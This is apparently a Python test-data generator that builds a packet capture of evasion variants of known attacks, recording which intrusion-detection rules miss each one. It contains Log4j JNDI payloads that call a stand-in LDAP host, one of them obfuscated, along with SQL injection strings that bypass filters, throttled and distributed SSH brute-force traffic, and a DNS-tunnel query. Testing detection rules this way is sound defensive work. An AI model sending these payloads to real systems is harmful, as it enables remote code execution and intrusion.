#!/usr/bin/env python3
"""
gen_evasion_pcap.py - the same attacks, changed so they might slip past the rules.

Each case records whether the current rules catch it. Listing the misses is the
point: it says what these rules cannot do.
"""

from __future__ import annotations

import time

from gen_test_pcap import MAC_CLIENT, MAC_SERVER, SYN, PcapWriter, dns_query, eth, http_exchange, ipv4, tcp

# (name, source address, sid that should fire, caught today?, why)
CASES = [
    ("Log4j lookup hidden with ${lower:j}", "203.0.113.101", 1000005, True, "rule looks for nested lookups"),
    ("Log4j lookup in the URL, not a header", "203.0.113.102", 1000005, False, "rule reads headers only"),
    ("SQL injection with comments instead of spaces", "203.0.113.103", 1000006, False, "rule expects spaces or plus signs"),
    ("SQL injection with quoted text ('a'='a')", "203.0.113.104", 1000006, True, "added in rev 2"),
    ("Slow SSH guessing, 4 tries 30 seconds apart", "203.0.113.105", 1000003, False, "only 4 attempts; rule needs 5"),
    ("SSH guessing from 8 addresses, one try each", "203.0.113.110", 1000003, False, "counter follows one source"),
    ("DNS tunnel with 40-character labels", "192.0.2.106", 1000008, False, "rule needs 50 or more"),
    ("Password sent as JSON over plain HTTP", "192.0.2.107", 1000004, False, "rule reads form fields only"),
]


def syn(w: PcapWriter, src: str, sport: int, advance: float) -> None:
    seg = tcp(src, "192.0.2.12", sport, 22, 4000 + sport, 0, SYN)
    w.write(eth(MAC_SERVER, MAC_CLIENT) + ipv4(src, "192.0.2.12", 6, seg, sport % 60000), advance=advance)


def get(w: PcapWriter, src: str, sport: int, path: bytes, extra: bytes = b"") -> None:
    http_exchange(w, src, "192.0.2.10", sport,
                  b"GET " + path + b" HTTP/1.1\r\nHost: 192.0.2.10\r\nUser-Agent: curl/8.4.0\r\n" + extra + b"\r\n")


def build(path: str) -> None:
    w = PcapWriter(path, time.time() - 3600)
    get(w, "203.0.113.101", 42001, b"/", b"X-Api-Version: ${${lower:j}ndi:ldap://198.51.100.200/a}\r\n")
    get(w, "203.0.113.102", 42002, b"/?x=$%7Bjndi:ldap://198.51.100.200/a%7D")
    get(w, "203.0.113.103", 42003, b"/i.php?id=1%27/**/or/**/1=1")
    get(w, "203.0.113.104", 42004, b"/i.php?id=1%27%20or%20%27a%27=%27a")
    # Four tries, 30s apart: an attacker throttling below the rule's 5-in-60
    # count. Deliberately fewer than 5 so the miss is deterministic across
    # Suricata builds, not a timing coincidence at the window boundary.
    for i in range(4):
        syn(w, "203.0.113.105", 57000 + i, 30.0)
    for i in range(8):
        syn(w, f"203.0.113.{110 + i}", 57100 + i, 1.0)
    dns_query(w, "192.0.2.106", "198.51.100.1", 53001, "a" * 40 + "." + "b" * 40 + ".t.example-bad.org", 401)
    body = b'{"username":"admin","password":"hunter2"}'
    http_exchange(w, "192.0.2.107", "198.51.100.44", 45600,
                  b"POST /api/login HTTP/1.1\r\nHost: legacy.example.org\r\nUser-Agent: app/1.0\r\n"
                  b"Content-Type: application/json\r\nContent-Length: " + str(len(body)).encode() + b"\r\n\r\n" + body)
    w.close()
